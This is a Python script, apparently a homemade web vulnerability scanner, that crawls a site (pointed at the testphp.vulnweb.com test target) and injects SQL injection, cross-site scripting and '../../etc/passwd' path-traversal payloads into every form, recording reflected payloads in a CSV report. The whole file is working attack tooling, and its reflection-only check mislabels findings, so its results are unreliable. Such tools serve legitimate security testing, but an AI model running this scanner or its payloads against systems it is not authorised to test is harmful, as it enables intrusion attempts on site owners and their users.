import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
import csv
from datetime import datetime

# ===================== CONFIGURATION =====================

target_url = "http://testphp.vulnweb.com/"

# Optional login (uncomment if needed)
# login_url = "http://target.com/login.php"
# credentials = {"username": "admin", "password": "admin"}

# Payloads with severity
payloads = {
    "' OR '1'='1": "High",
    "' OR '1'='1' --": "High",
    "' OR 1=1#": "High",
    "<script>alert(1)</script>": "High",
    "<img src=x onerror=alert(1)>": "High",
    "<svg/onload=alert(1)>": "High",
    "../../etc/passwd": "Medium"
}

# CSV report file
csv_file = "vulnerabilities_report.csv"

# ===================== SESSION SETUP =====================

session = requests.Session()


# ===================== FUNCTION DEFINITIONS =====================

def get_forms(url):
    try:
        response = session.get(url)
        soup = BeautifulSoup(response.text, "html.parser")
        return soup.find_all("form")
    except:
        return []

def test_form(url, form, payloads, writer):
    inputs = form.find_all("input")
    action = form.get("action")
    method = form.get("method", "get").lower()

    if not action.startswith("http"):
        action = urljoin(url, action)

    for payload, severity in payloads.items():
        data = {}
        for input_tag in inputs:
            name = input_tag.get("name")
            type_ = input_tag.get("type", "text")
            if type_ in ["text", "search", "password"]:
                data[name] = payload
            else:
                data[name] = "test"

        try:
            if method == "post":
                response = session.post(action, data=data)
            else:
                response = session.get(action, params=data)
        except Exception as e:
            print(f"[-] Error submitting form: {e}")
            continue

        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if payload in response.text:
            output = f"[!] {severity} severity vulnerability at {action} with payload: {payload}"
            print(output)
            writer.writerow([timestamp, action, payload, severity])
        else:
            output = f"[-] Payload not reflected at {action}: {payload}"
            print(output)

def get_links(url):
    try:
        response = session.get(url)
        soup = BeautifulSoup(response.text, "html.parser")
        links = set()
        for a_tag in soup.find_all("a", href=True):
            href = urljoin(url, a_tag['href'])
            if urlparse(href).netloc == urlparse(target_url).netloc:
                links.add(href)
        return links
    except:
        return set()

# ===================== MAIN SCANNER =====================

visited = set()
urls_to_visit = [target_url]

# Create CSV report and write header
with open(csv_file, mode='w', newline='', encoding='utf-8') as f:
    writer = csv.writer(f)
    writer.writerow(["Timestamp", "URL", "Payload", "Severity"])

    while urls_to_visit:
        url = urls_to_visit.pop(0)
        if url in visited:
            continue
        visited.add(url)

        print(f"\n[*] Scanning: {url}")

        forms = get_forms(url)
        print(f"[*] Found {len(forms)} forms on {url}")

        for form in forms:
            test_form(url, form, payloads, writer)

        links = get_links(url)
        for link in links:
            if link not in visited and link not in urls_to_visit:
                urls_to_visit.append(link)

print("\n[*] Scan complete. Results saved to vulnerabilities_report.csv")
